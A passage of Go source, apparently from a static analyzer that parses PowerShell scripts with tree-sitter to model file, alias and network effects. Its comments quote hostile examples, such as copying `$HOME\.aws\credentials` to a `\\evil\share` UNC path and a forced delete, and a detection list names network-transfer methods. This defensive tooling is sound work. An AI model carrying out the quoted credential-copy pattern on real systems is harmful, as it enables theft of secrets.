func isRangeExpr(n *gotreesitter.Node, lang *gotreesitter.Language, src []byte) bool {
	if n == nil || n.Type(lang) != "command" {
		return false
	}
	name := findDirect(n, "command_name", lang)
	if name == nil || !strings.Contains(name.Text(src), "..") {
		return false
	}
	return len(directChildren(n, "command_elements", lang)) == 0
}

// headerStmts walks a control-flow header expression (an if/elseif condition, a
// while/do condition, a foreach iterable, a for header clause) into a side
// statement list, so the commands it contains are lowered in place before the
// construct's body. The header is marked as such, so a range expression's
// pseudo-command is skipped rather than treated as an unknown command.
func (w *walker) headerStmts(n *gotreesitter.Node) []*Stmt {
	if n == nil {
		return nil
	}
	prev := w.skipRange
	w.skipRange = true
	out := w.walkInto(n)
	w.skipRange = prev
	return out
}

// function records a function definition's name without descending into its
// body. The name is keyed case-insensitively, because PowerShell command and
// function names are case-insensitive: `function get-content { … }` must shadow
// a later `Get-Content` call exactly as the canonical spelling would.
func (w *walker) function(n *gotreesitter.Node) {
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		if ch.Type(w.lang) == "function_name" {
			name := strings.ToLower(ch.Text(w.src))
			w.prog.Funcs[name] = true
			if w.prog.FuncBodies == nil {
				w.prog.FuncBodies = map[string]string{}
			}
			// The recorded text is the function's body — the program block
			// the grammar attaches under the statement — not the whole
			// statement span: the span includes the header carrying the
			// function's own name, and a name that happens to equal a
			// download primitive (`function Invoke-RestMethod`, the
			// cmdlet-shadowing wrapper spelling) would then match the
			// primitive scan without any download in the body. Only the
			// code the function runs is scanned. If the grammar ever
			// yields no program child, the whole span is kept as the
			// sound-direction fallback.
			stmt := ch.Parent()
			record := stmt.Text(w.src)
			for i := 0; i < stmt.ChildCount(); i++ {
				if c := stmt.Child(i); c != nil && (c.Type(w.lang) == "script_block" || c.Type(w.lang) == "program") {
					record = c.Text(w.src)
					break
				}
			}
			w.prog.FuncBodies[name] = record
		}
	}
}

// definitionReason renders the ⊤ reason for a definition the walker keeps
// opaque: ADR-0014 makes a class, a trap handler and a parameter block opaque,
// and an opaque construct lowers to ⊤ rather than to nothing.
func (w *walker) definitionReason(n *gotreesitter.Node) string {
	switch n.Type(w.lang) {
	case "class_statement":
		return "class definition is opaque"
	case "trap_statement":
		return "trap handler is opaque"
	default:
		return "param block is opaque"
	}
}

// switchReason renders a reason for a switch_statement, noting the file it reads
// when it is the -File form.
func (w *walker) switchReason(n *gotreesitter.Node) string {
	if f := findType(n, "switch_filename", w.lang); f != nil {
		return "switch -File " + f.Text(w.src) + " is not modelled"
	}
	return "switch construct is not modelled"
}

// staticInvocation renders a human-readable reason for a [Type]::Method node.
func (w *walker) staticInvocation(n *gotreesitter.Node) string {
	for i := 0; i < n.ChildCount(); i++ {
		if ch := n.Child(i); ch.Type(w.lang) == "type_literal" {
			return "static .NET invocation " + ch.Text(w.src)
		}
	}
	return "static .NET invocation"
}

// aliasDecl extracts a literal (name, value) pair from a Set-Alias/New-Alias
// command, unquoting each side. It reports ok=false when the command is not an
// alias declaration or either side is not statically known.
func aliasDecl(c *Command) (name, value string, ok bool) {
	if c == nil {
		return "", "", false
	}
	switch strings.ToLower(strings.TrimSpace(c.Name)) {
	case "set-alias", "new-alias", "sal", "nal":
	default:
		return "", "", false
	}
	nameWord := c.ParamValue("name")
	valueWord := c.ParamValue("value")
	if nameWord == nil && len(c.Args) >= 1 {
		nameWord = c.Args[0]
	}
	if valueWord == nil && len(c.Args) >= 2 {
		valueWord = c.Args[1]
	}
	if nameWord == nil || valueWord == nil || !nameWord.Literal || !valueWord.Literal {
		return "", "", false
	}
	name = unquoteWord(nameWord.Text)
	value = unquoteWord(valueWord.Text)
	if name == "" || value == "" {
		return "", "", false
	}
	return name, value, true
}

// maybeDeclareAlias records an alias declared by Set-Alias/New-Alias with a
// literal name and value, so subsequent calls can resolve it. Aliases are keyed
// by their folded name, because PowerShell alias names are case-insensitive and
// a later declaration of the same name (in any case) replaces the earlier one.
func (w *walker) maybeDeclareAlias(c *Command) {
	name, value, ok := aliasDecl(c)
	if !ok {
		return
	}
	w.prog.Aliases[strings.ToLower(name)] = value
}

// unquoteWord strips one matching pair of surrounding single or double quotes,
// so `'Remove-Item'` (a quoted alias target or operand) resolves to its real
// text rather than a quoted, unknown spelling.
func unquoteWord(s string) string {
	if len(s) >= 2 {
		if (s[0] == '\'' && s[len(s)-1] == '\'') || (s[0] == '"' && s[len(s)-1] == '"') {
			return s[1 : len(s)-1]
		}
	}
	return s
}

// command builds a Command from a `command` node.
func (w *walker) command(n *gotreesitter.Node) *Command {
	c := &Command{Pos: w.pos(n), Text: n.Text(w.src)}
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		switch ch.Type(w.lang) {
		case "command_invokation_operator":
			switch strings.TrimSpace(ch.Text(w.src)) {
			case ".":
				c.DotSource = true
			case "&":
				c.CallOperator = true
			}
		case "command_name":
			c.Name = ch.Text(w.src)
			c.NameWord = w.word(ch)
		case "command_name_expr":
			// A name derived from a sub-expression — `& (Get-Command x)`,
			// `& $cmd`, `& $env:ComSpec` — is not statically known. The inner
			// command's name must not be mistaken for the invoked name, so the
			// invocation is flagged computed and lowers to ⊤.
			w.nameExpr(c, ch)
			c.ComputedName = true
		case "command_elements":
			w.elements(c, ch)
		}
	}
	if bunName(c.Name) && !n.HasError() {
		c.bunArgs = w.literalBunArgs(n)
	}
	return c
}

// nameExpr extracts the command name from a command_name_expr, flagging a
// computed (non-literal) name such as the variable in `& $cmd`.
func (w *walker) nameExpr(c *Command, n *gotreesitter.Node) {
	var visit func(*gotreesitter.Node)
	visit = func(x *gotreesitter.Node) {
		switch x.Type(w.lang) {
		case "command_name":
			if c.Name == "" {
				c.Name = x.Text(w.src)
				c.NameWord = w.word(x)
			}
		case "variable":
			c.ComputedName = true
			if c.NameWord == nil {
				c.NameWord = w.word(x)
			}
		}
		for i := 0; i < x.ChildCount(); i++ {
			visit(x.Child(i))
		}
	}
	visit(n)
}

// elements walks command_elements, splitting it into named parameters,
// parameter→value bindings, positional operands and redirections.
func (w *walker) elements(c *Command, n *gotreesitter.Node) {
	var (
		pending *Param
		// colonValue is set after a switch parameter is followed by a colon
		// separator (`-Confirm:`): the next token is that switch's inline value
		// and must not leak into the operand list as a spurious target.
		colonValue bool
	)
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		switch ch.Type(w.lang) {
		case "command_argument_sep":
			if strings.TrimSpace(ch.Text(w.src)) == ":" && pending != nil &&
				(isSwitchPrefix(pending.Bare()) || takesValue(pending.Bare())) {
				colonValue = true
			}
			continue
		case "command_parameter":
			p := &Param{Pos: w.pos(ch), Name: ch.Text(w.src)}
			c.Params = append(c.Params, p)
			pending = p
			colonValue = false
			continue
		case "redirection":
			c.Redirs = append(c.Redirs, w.redirect(ch))
			continue
		case "ERROR":
			// The grammar cannot split a PowerShell comma-separated argument
			// list (a,b) into elements: it swallows the separator and the tail
			// into an ERROR node. Rather than bind a garbled operand set, mark
			// the whole command for ⊤.
			if strings.Contains(ch.Text(w.src), ",") {
				c.ArrayComma = true
			}
			continue
		}
		if colonValue {
			// The token belongs to the preceding parameter: `-Confirm:$false`
			// for a switch, and `-Verb:RunAs` for a value parameter (the colon
			// form PowerShell accepts for both, Finding 32).
			if pending != nil && takesValue(pending.Bare()) {
				wd := w.word(ch)
				c.Bindings = append(c.Bindings, &Binding{Param: pending, Value: wd})
			}
			colonValue, pending = false, nil
			continue
		}
		// A redirection written without a separating space (`>file`, `2>file`,
		// `>>file`) is emitted as a single operand token, not a redirection
		// node; recognise it before treating it as an operand.
		if r, ok := inlineRedirect(w.pos(ch), ch.Text(w.src)); ok {
			c.Redirs = append(c.Redirs, r)
			continue
		}
		// A grammar node whose text spans several operands (Finding 108) is
		// split into one token per operand before it is bound: a variable with
		// a dotted path segment (`$HOME\.aws\credentials \\evil\share\x.txt`)
		// is parsed as one error-bearing member_access whose text carries the
		// destination too, so binding it as one word reported a single
		// unresolved target and the UNC destination vanished from the report.
		for _, tok := range operandTokens(ch, w.lang, w.src, w.pos(ch)) {
			if colonValue {
				// The token belongs to the preceding parameter: `-Confirm:$false`
				// for a switch, and `-Verb:RunAs` for a value parameter (the colon
				// form PowerShell accepts for both, Finding 32).
				if pending != nil && takesValue(pending.Bare()) {
					c.Bindings = append(c.Bindings, &Binding{Param: pending, Value: w.wordOf(tok)})
				}
				colonValue, pending = false, nil
				continue
			}
			// A redirection written without a separating space (`>file`, `2>file`,
			// `>>file`) is emitted as a single operand token, not a redirection
			// node; recognise it before treating it as an operand.
			if r, ok := inlineRedirect(tok.pos, tok.text); ok {
				c.Redirs = append(c.Redirs, r)
				continue
			}
			if tok.param {
				p := &Param{Pos: tok.pos, Name: tok.text}
				c.Params = append(c.Params, p)
				pending = p
				continue
			}
			wd := w.wordOf(tok)
			if pending != nil && (!isSwitchPrefix(pending.Bare()) || takesValue(pending.Bare())) {
				c.Bindings = append(c.Bindings, &Binding{Param: pending, Value: wd})
			} else {
				c.Args = append(c.Args, wd)
			}
			pending = nil
		}
	}
}

// wordOf builds a Word from one argument token, classifying environment,
// variable and splatting references exactly as word does for a grammar node.
func (w *walker) wordOf(tok operandToken) *Word {
	wd := &Word{Pos: tok.pos, Text: tok.text, Literal: !strings.ContainsAny(tok.text, "$`")}
	if name, ok := envRef(tok.text); ok {
		wd.EnvName = name
	} else if name, ok := varRef(tok.text); ok {
		wd.VarName = name
	}
	if name, ok := splatRef(tok.text); ok {
		wd.Splat = true
		wd.VarName = name
	}
	return wd
}

// operandToken is one argument token of a command: its text, its source
// position, and whether it is spelled as a parameter (-Name).
type operandToken struct {
	text  string
	pos   Pos
	param bool
}

// operandTokens flattens one command_elements child into the argument tokens
// it denotes. Normally that is the node's own text as one token. A node the
// grammar could not resolve (it carries ERROR children) whose text spans
// several operands — the `$HOME\.aws\credentials \\evil\share\x.txt` shape,
// a member_access whose dotted segments swallowed the whitespace-separated
// destination — is split on its unquoted whitespace, so each operand becomes
// its own word (Finding 108). A token spelled `-Name` is a parameter, so a
// split `-Destination \\evil\…` binds as a parameter and its value rather than
// as one operand.
//
// Composite literals are never split: a hashtable or array carries spaces and
// separators *inside* its own syntax (`@{Name='c'; CommandLineTemplate='cmd /c x'}`),
// which the element walker does not re-tokenise.
func operandTokens(n *gotreesitter.Node, lang *gotreesitter.Language, src []byte, pos Pos) []operandToken {
	if n == nil {
		return nil
	}
	text := n.Text(src)
	if !n.HasError() || !strings.ContainsAny(text, " \t") ||
		strings.HasPrefix(strings.TrimSpace(text), "@{") ||
		strings.HasPrefix(strings.TrimSpace(text), "@(") ||
		strings.HasPrefix(strings.TrimSpace(text), "(") ||
		strings.HasPrefix(strings.TrimSpace(text), "{") {
		return []operandToken{{text: text, pos: pos, param: isParamToken(text)}}
	}
	parts := splitUnquotedSpaces(text)
	toks := make([]operandToken, 0, len(parts))
	for _, p := range parts {
		toks = append(toks, operandToken{
			text:  p.text,
			pos:   Pos{Line: pos.Line, Col: pos.Col + p.offset, Offset: pos.Offset + p.offset},
			param: isParamToken(p.text),
		})
	}
	return toks
}

// isParamToken reports whether an argument token is spelled as a parameter
// (`-Name`, a dash followed by an identifier-like name) rather than a value.
func isParamToken(text string) bool {
	return len(text) > 1 && text[0] == '-' && text[1] != '-' && isVarNameLike(text[1:])
}

// spacedPart is one whitespace-separated part of a token text together with
// its byte offset within that text.
type spacedPart struct {
	text   string
	offset int
}

// splitUnquotedSpaces splits s on runs of spaces/tabs outside single- or
// double-quoted sections (a backtick escapes the next character inside a
// double-quoted string), returning each part and its byte offset.
func splitUnquotedSpaces(s string) []spacedPart {
	var parts []spacedPart
	start := -1
	i := 0
	flush := func(end int) {
		if start >= 0 && end > start {
			parts = append(parts, spacedPart{text: s[start:end], offset: start})
		}
		start = -1
	}
	for i < len(s) {
		c := s[i]
		switch c {
		case ' ', '\t':
			flush(i)
			i++
		case '\'', '"':
			q := c
			if start < 0 {
				start = i
			}
			i++
			for i < len(s) && s[i] != q {
				if s[i] == '`' {
					i++
				}
				i++
			}
			if i < len(s) {
				i++
			}
		case '`':
			if start < 0 {
				start = i
			}
			i += 2
		default:
			if start < 0 {
				start = i
			}
			i++
		}
	}
	flush(len(s))
	return parts
}

// inlineRedirect recognises a redirection written without a separating space
// (`>file`, `>>file`, `2>file`, `*>file`), which the PowerShell grammar emits as
// a single operand token rather than a redirection node. It returns the
// operator and the target file name. A bare operator or a stream merge
// (`2>&1`, whose target is a file descriptor, not a path) is not a file write
// and reports ok=false.
func inlineRedirect(p Pos, text string) (*Redirect, bool) {
	s := strings.TrimSpace(text)
	if s == "" {
		return nil, false
	}
	i := 0
	for i < len(s) && (s[i] == '*' || (s[i] >= '0' && s[i] <= '9')) {
		i++
	}
	if i >= len(s) || s[i] != '>' {
		return nil, false
	}
	j := i + 1
	if j < len(s) && s[j] == '>' {
		j++
	}
	file := s[j:]
	if file == "" || strings.HasPrefix(file, "&") {
		return nil, false
	}
	return &Redirect{
		Pos:  p,
		Op:   s[:j],
		Word: &Word{Pos: p, Text: file, Literal: !strings.ContainsAny(file, "$`")},
	}, true
}

// redirect builds a Redirect from a `redirection` node.
func (w *walker) redirect(n *gotreesitter.Node) *Redirect {
	r := &Redirect{Pos: w.pos(n)}
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		switch ch.Type(w.lang) {
		case "file_redirection_operator":
			r.Op = strings.TrimSpace(ch.Text(w.src))
		case "merging_redirection_operator":
			// A stream merge (2>&1, *>&1) duplicates a file descriptor; it does
			// not name a file. The op text (which contains '&') tells the
			// lowerer to skip it.
			r.Op = strings.TrimSpace(ch.Text(w.src))
		case "redirected_file_name":
			r.Word = w.firstWord(ch)
		}
	}
	return r
}

// firstWord returns the first named leaf-ish child of n as a Word.
func (w *walker) firstWord(n *gotreesitter.Node) *Word {
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		if ch.Type(w.lang) == "command_argument_sep" {
			continue
		}
		if ch.IsNamed() {
			return w.word(ch)
		}
	}
	return nil
}

// assignment builds an Assign from an assignment_expression node. Every plain
// variable on the left becomes a target ($a,$b = 1,2); a member or index target
// ($o.Prop, $f[0]) contributes no target and invalidates its base variable
// instead, and the right-hand side is walked into Assign.RHS so the lowerer
// runs its commands before the assignment binds its value; a pure-expression
// RHS leaves RHS nil.
func (w *walker) assignment(n *gotreesitter.Node) *Assign {
	a := &Assign{Pos: w.pos(n)}
	var valueNode *gotreesitter.Node
	opSeen := false
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		switch ch.Type(w.lang) {
		case "left_assignment_expression":
			w.assignTargets(a, ch)
		case "assignement_operator":
			a.Op = ch.Text(w.src)
			opSeen = true
		default:
			// The value is whatever follows the operator (a pipeline, a
			// literal, a parenthesised expression, an array…).
			if opSeen && valueNode == nil {
				valueNode = ch
			}
		}
	}
	if len(a.Targets) > 0 {
		a.TargetWord = a.Targets[0]
	}
	// An unrecognised left-hand side (`[IO.FileInfo]$f = …`, `[void]$v = …`, a
	// cast or a complex target the target walker cannot name) must not discard
	// the whole statement: the right-hand-side commands still execute. Create
	// the Assign with no target so the lowerer degrades the assignment itself
	// to ⊤ (its empty-target guard) while the RHS statements are lowered in
	// place (Finding 5). Only an assignment with neither a target nor any RHS
	// node is genuinely empty.
	if a.TargetWord == nil && len(a.Invalidate) == 0 && valueNode == nil {
		return nil
	}
	if valueNode != nil {
		text := valueNode.Text(w.src)
		a.Value = &Word{Pos: w.pos(valueNode), Text: text, Literal: !strings.ContainsAny(text, "$`")}
		a.RHS = w.walkInto(valueNode)
		if ht := parseHashtable(text, w.pos(valueNode)); ht != nil {
			a.Hash = ht
		}
	}
	if a.TargetWord != nil {
		a.Drive, a.Name = classifyVar(a.TargetWord.Text)
	}
	return a
}

// assignTargets classifies one left_assignment_expression: a plain variable is
// an assignment target, while a member/index expression has no target of its
// own — its base variable is recorded for invalidation ("$o.Prop = v" does not
// make $o equal to v) and any variable inside the subscript is not a target at
// all ("$a[$i] = v" writes $a, never $i).
func (w *walker) assignTargets(a *Assign, n *gotreesitter.Node) {
	leaf := exprLeaf(n, w.lang)
	if leaf == nil {
		return
	}
	elems := []*gotreesitter.Node{leaf}
	if leaf.Type(w.lang) == "array_literal_expression" {
		elems = namedChildren(leaf)
	}
	for _, e := range elems {
		got := exprLeaf(e, w.lang)
		if got == nil {
			continue
		}
		switch got.Type(w.lang) {
		case "variable":
			a.Targets = append(a.Targets, w.word(got))
		case "member_access", "element_access":
			if base := findType(got, "variable", w.lang); base != nil {
				a.Invalidate = append(a.Invalidate, w.word(base))
			}
		}
	}
}

// exprLeaf unwraps an expression node's single-named-child chain down to the
// node that carries the expression's shape: `$a` → the variable node,
// `$o.Prop` → the member_access node, `$a, $b` → the array_literal_expression
// (whose two named children are the elements).
func exprLeaf(n *gotreesitter.Node, lang *gotreesitter.Language) *gotreesitter.Node {
	for n != nil {
		named := namedChildren(n)
		if len(named) != 1 {
			return n
		}
		n = named[0]
	}
	return nil
}

// namedChildren returns n's immediate named children.
func namedChildren(n *gotreesitter.Node) []*gotreesitter.Node {
	if n == nil {
		return nil
	}
	var out []*gotreesitter.Node
	for i := 0; i < n.ChildCount(); i++ {
		if ch := n.Child(i); ch != nil && ch.IsNamed() {
			out = append(out, ch)
		}
	}
	return out
}

// condWord builds the raw condition word of a control-flow header.
func (w *walker) condWord(n *gotreesitter.Node) *Word {
	text := n.Text(w.src)
	return &Word{Pos: w.pos(n), Text: text, Literal: !strings.ContainsAny(text, "$`")}
}

// ifStatement builds an if/elseif…/else statement. The if arm's condition is
// the statement's own pipeline; each elseif_clause contributes another arm;
// the else_clause's block becomes Else. Each arm carries the statements of its
// condition pipeline (Head), because PowerShell evaluates the condition — an
// `if (Remove-Item -Force C:\x) { }` deletes the file.
func (w *walker) ifStatement(n *gotreesitter.Node) *Stmt {
	is := &IfStmt{Pos: w.pos(n)}
	armIdx := -1 // index of the arm awaiting its body
	closeArm := func(block *gotreesitter.Node) {
		if armIdx >= 0 {
			is.Arms[armIdx].Body = w.walkInto(block)
			armIdx = -1
		}
	}
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		switch ch.Type(w.lang) {
		case "pipeline":
			is.Arms = append(is.Arms, Branch{Pos: w.pos(ch), Cond: w.condWord(ch), Head: w.headerStmts(ch)})
			armIdx = len(is.Arms) - 1
		case "statement_block":
			closeArm(ch)
		case "elseif_clauses":
			for _, ec := range directChildren(ch, "elseif_clause", w.lang) {
				for _, c := range directChildren(ec, "pipeline", w.lang) {
					is.Arms = append(is.Arms, Branch{Pos: w.pos(c), Cond: w.condWord(c), Head: w.headerStmts(c)})
					armIdx = len(is.Arms) - 1
				}
				for _, b := range directChildren(ec, "statement_block", w.lang) {
					closeArm(b)
				}
			}
		case "else_clause":
			for _, b := range directChildren(ch, "statement_block", w.lang) {
				is.Else = append(is.Else, w.walkInto(b)...)
			}
		}
	}
	if len(is.Arms) == 0 {
		return nil
	}
	return &Stmt{Kind: KindIf, Pos: is.Pos, If: is}
}

// loopStatement builds a foreach/for/while/do statement. The header clauses
// (the foreach iterable, the while/do condition, the for initializer, condition
// and iterator) are walked into Head, so the commands they contain are lowered
// in place.
func (w *walker) loopStatement(n *gotreesitter.Node) *Stmt {
	lp := &LoopStmt{Pos: w.pos(n)}
	switch n.Type(w.lang) {
	case "foreach_statement":
		lp.Text = "foreach"
		for _, ch := range directChildren(n, "variable", w.lang) {
			lp.Var = w.word(ch)
			break
		}
		for _, ch := range directChildren(n, "pipeline", w.lang) {
			text := ch.Text(w.src)
			lp.Iter = &Word{Pos: w.pos(ch), Text: text, Literal: !strings.ContainsAny(text, "$`")}
			lp.Head = w.headerStmts(ch)
			break
		}
	case "while_statement":
		lp.Text = "while"
		for _, ch := range directChildren(n, "while_condition", w.lang) {
			lp.Cond = w.condWord(ch)
			lp.Head = w.headerStmts(ch)
			break
		}
	case "do_statement":
		lp.Text = "do"
		for _, ch := range directChildren(n, "while_condition", w.lang) {
			lp.Cond = w.condWord(ch)
			lp.Head = w.headerStmts(ch)
			break
		}
	case "for_statement":
		lp.Text = "for"
		// The initializer runs once, then the condition and the iterator on
		// every iteration: all three are header expressions whose commands are
		// evaluated, in source order.
		for _, typ := range []string{"for_initializer", "for_condition", "for_iterator"} {
			for _, ch := range directChildren(n, typ, w.lang) {
				lp.Head = append(lp.Head, w.headerStmts(ch)...)
			}
		}
	}
	for _, b := range directChildren(n, "statement_block", w.lang) {
		lp.Body = w.walkInto(b)
		break
	}
	if len(lp.Body) == 0 && lp.Var == nil && lp.Cond == nil && len(lp.Head) == 0 {
		return nil
	}
	return &Stmt{Kind: KindLoop, Pos: lp.Pos, Loop: lp}
}

// tryStatement builds a try/catch…/finally statement: the body, every catch
// handler and the finally block are lowered as one conservative superset.
func (w *walker) tryStatement(n *gotreesitter.Node) *Stmt {
	ts := &TryStmt{Pos: w.pos(n)}
	for _, b := range directChildren(n, "statement_block", w.lang) {
		ts.Body = append(ts.Body, w.walkInto(b)...)
		break
	}
	for _, cc := range directChildren(n, "catch_clauses", w.lang) {
		for _, c := range directChildren(cc, "catch_clause", w.lang) {
			for _, b := range directChildren(c, "statement_block", w.lang) {
				ts.Catch = append(ts.Catch, w.walkInto(b)...)
			}
		}
	}
	for _, fc := range directChildren(n, "finally_clause", w.lang) {
		for _, b := range directChildren(fc, "statement_block", w.lang) {
			ts.Finally = append(ts.Finally, w.walkInto(b)...)
		}
	}
	if len(ts.Body) == 0 && len(ts.Catch) == 0 && len(ts.Finally) == 0 {
		return nil
	}
	return &Stmt{Kind: KindTry, Pos: ts.Pos, Try: ts}
}

// parseHashtable parses a @{…} literal's Name=Value entries (separated by `;`
// or newlines); the first `=` or `:` outside quotes separates an entry's name
// from its value. Anything else (nested hashtables, expressions) yields nil —
// the literal then stays a raw word.
func parseHashtable(text string, pos Pos) *Hashtable {
	t := strings.TrimSpace(text)
	if !strings.HasPrefix(t, "@{") || !strings.HasSuffix(t, "}") {
		return nil
	}
	inner := t[2 : len(t)-1]
	ht := &Hashtable{Pos: pos}
	for _, part := range splitTopLevelEntries(inner) {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		i := indexEntrySep(part)
		if i <= 0 {
			return nil // an unrecognised entry poisons the whole literal
		}
		name := strings.TrimSpace(part[:i])
		value := strings.TrimSpace(part[i+1:])
		if name == "" || value == "" || !isVarNameLike(name) {
			return nil
		}
		ht.Entries = append(ht.Entries, HEntry{
			Name:  name,
			Value: &Word{Text: value, Literal: !strings.ContainsAny(value, "$`")},
		})
	}
	if len(ht.Entries) == 0 {
		return nil
	}
	return ht
}

// splitTopLevelEntries splits s on `;` and newlines outside quotes.
func splitTopLevelEntries(s string) []string {
	var parts []string
	last := 0
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '\'', '"':
			q := s[i]
			i++
			for i < len(s) && s[i] != q {
				if s[i] == '`' {
					i++
				}
				i++
			}
		case ';', '\n':
			parts = append(parts, s[last:i])
			last = i + 1
		}
	}
	return append(parts, s[last:])
}

// indexEntrySep returns the index of the entry separator (the first `=` or
// `:` outside quotes), or -1.
func indexEntrySep(s string) int {
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '\'', '"':
			q := s[i]
			i++
			for i < len(s) && s[i] != q {
				if s[i] == '`' {
					i++
				}
				i++
			}
		case '=', ':':
			return i
		}
	}
	return -1
}

// isVarNameLike reports whether s is a plausible parameter name (letters,
// digits, underscores).
func isVarNameLike(s string) bool {
	for i := 0; i < len(s); i++ {
		c := s[i]
		if !isNameChar(c) {
			return false
		}
	}
	return len(s) > 0
}

// directChildren returns the node's immediate children of the given type.
func directChildren(n *gotreesitter.Node, typ string, lang *gotreesitter.Language) []*gotreesitter.Node {
	if n == nil {
		return nil
	}
	var out []*gotreesitter.Node
	for i := 0; i < n.ChildCount(); i++ {
		if ch := n.Child(i); ch != nil && ch.Type(lang) == typ {
			out = append(out, ch)
		}
	}
	return out
}

// findType returns the first descendant of n whose type is typ.
func findType(n *gotreesitter.Node, typ string, lang *gotreesitter.Language) *gotreesitter.Node {
	if n == nil {
		return nil
	}
	if n.Type(lang) == typ {
		return n
	}
	for i := 0; i < n.ChildCount(); i++ {
		if got := findType(n.Child(i), typ, lang); got != nil {
			return got
		}
	}
	return nil
}

// findDirect returns the first immediate child of n whose type is typ.
func findDirect(n *gotreesitter.Node, typ string, lang *gotreesitter.Language) *gotreesitter.Node {
	if n == nil {
		return nil
	}
	for i := 0; i < n.ChildCount(); i++ {
		if ch := n.Child(i); ch != nil && ch.Type(lang) == typ {
			return ch
		}
	}
	return nil
}

// word builds a Word from a node, classifying environment/variable references
// and splatting.
func (w *walker) word(n *gotreesitter.Node) *Word {
	return w.wordOf(operandToken{text: n.Text(w.src), pos: w.pos(n)})
}

// splatRef reports whether s is a splatting reference (@name, @{name}) and
// returns the splatted variable name. Hashtable/array literals such as @{} and
// @() are not splatting and are rejected.
func splatRef(s string) (string, bool) {
	if !strings.HasPrefix(s, "@") {
		return "", false
	}
	body := s[1:]
	if body == "" {
		return "", false
	}
	if strings.HasPrefix(body, "{") && strings.HasSuffix(body, "}") {
		inner := body[1 : len(body)-1]
		if isVarName(inner) {
			return inner, true
		}
		return "", false
	}
	if isVarName(body) {
		return body, true
	}
	return "", false
}

// isVarName reports whether s is a non-empty bare identifier ([A-Za-z_][A-Za-z0-9_]*).
func isVarName(s string) bool {
	if s == "" {
		return false
	}
	for i := 0; i < len(s); i++ {
		c := s[i]
		switch {
		case c == '_' || (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z'):
		case c >= '0' && c <= '9' && i > 0:
		default:
			return false
		}
	}
	return true
}

// memberNetMethods are the WebClient/WebRequest member methods whose NAME is
// a network transfer regardless of the receiver's type: a download or upload
// of content over the network. Matched case-insensitively against the
// invokation_expression's member name.
var memberNetMethods = map[string]bool{
	"downloadfile":   true,
	"downloadstring": true,
	"downloaddata":   true,
	// The WebClient EAP async siblings: the pre-TAP spellings an obfuscating
	// author picks just as readily as the TAP forms below.
	"downloadstringasync":     true,
	"downloaddataasync":       true,
	"uploadstringasync":       true,
	"uploadfileasync":         true,
	"uploaddataasync":         true,
	"downloadstringtaskasync": true,
	"downloadfiletaskasync":   true,
	"downloaddatataskasync":   true,
	"openreadtaskasync":       true,
	"openwritetaskasync":      true,
	"uploadfile":              true,
	"uploadstring":            true,
	"uploaddata":              true,
	"uploadfiletaskasync":     true,
	"uploadstringtaskasync":   true,
	"uploaddatataskasync":     true,
	"openread":                true,
	"openwrite":               true,
	// The System.Net.Http.HttpClient family: the modern download/upload
	// spellings. An unknown receiver keeps its ⊤ beside the stated fact, so
	// a same-named method on a local type over-reports in the safe
	// direction.
	"getasync":          true,
	"getstringasync":    true,
	"getstreamasync":    true,
	"getbytearrayasync": true,
	"getfromjsonasync":  true,
	"postasync":         true,
	"postasjsonasync":   true,
	"putasync":          true,
	"putasjsonasync":    true,
	"patchasync":        true,
	"deleteasync":       true,
	"sendasync":         true,
}

// memberNetMethod reports whether an invokation_expression names one of the
// net-transfer member methods, returning the method's spelling.
func memberNetMethod(n *gotreesitter.Node, lang *gotreesitter.Language, src []byte) (string, bool) {
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		if ch == nil {
			continue
		}
		if ch.Type(lang) == "member_name" {
			name := strings.TrimSpace(ch.Text(src))
			if memberNetMethods[strings.ToLower(strings.TrimSuffix(name, "()"))] {
				return name, true
			}
		}
	}
	return "", false
}

// pos converts a node's start into a Pos. When the source was normalized
// before parsing (normalizeSource), the position is mapped back onto the
// original bytes so reported locations address the script the user wrote.
func (w *walker) pos(n *gotreesitter.Node) Pos {
	p := n.StartPoint()
	pos := Pos{Line: int(p.Row) + 1, Col: int(p.Column) + 1, Offset: int(n.StartByte())}
	return w.pmap.orig(pos)
}

// ===========================================================================
// Variable reference helpers
// ===========================================================================

// unbrace strips a ${...} wrapper, leaving the $-prefixed body.
func unbrace(s string) string {
	if strings.HasPrefix(s, "${") && strings.HasSuffix(s, "}") && len(s) >= 3 {
		return "$" + s[2:len(s)-1]
	}
	return s
}

// envRef reports whether s is exactly an environment reference and returns the
// variable name. "$env:FOO" and "${env:FOO}" → ("FOO", true).
//
// The name must be a bare identifier, exactly as varRef requires of a plain
// variable: "$env:USERPROFILE\.aws\credentials" is a variable followed by a
// path segment, not one environment reference, so accepting the whole suffix
// as the name hid the path (Finding 108). Such a word is left unclassified and
// evaluates as a dynamic (unknown) word instead.
func envRef(s string) (string, bool) {
	b := unbrace(strings.TrimSpace(s))
	if len(b) >= 5 && strings.EqualFold(b[:5], "$env:") {
		if name := b[5:]; isVarName(name) {
			return name, true
		}
	}
	return "", false
}

// varRef reports whether s is exactly a plain variable reference and returns
// its name. "$x" and "${x}" → ("x", true). Names containing path or member
// punctuation are rejected, so "$env:USERPROFILE\\.ssh" is not a plain variable.
func varRef(s string) (string, bool) {
	b := unbrace(strings.TrimSpace(s))
	if !strings.HasPrefix(b, "$") {
		return "", false
	}
	name := b[1:]
	if name == "" || strings.ContainsAny(name, ":.\\/ ") {
		return "", false
	}
	return name, true
}

// ===========================================================================
// Effect constructors shared with lower.go
// ===========================================================================

// effectOf builds a fully-specified effect with the certainty implied by its
// mode, mirroring the binder's convention.
func effectOf(kind engine.EffectKind, target engine.Scope, mode engine.EffectMode, reversible bool) engine.Effect {
	return engine.Effect{
		Kind:       kind,
		Target:     target,
		Mode:       mode,
		Certainty:  certaintyOf(mode),
		Taint:      engine.TaintBottom(),
		Reversible: reversible,
	}
}

// certaintyOf maps an effect mode onto the certainty the frontend assigns when
// the corresponding construct is present.
func certaintyOf(m engine.EffectMode) engine.Certainty {
	switch m {
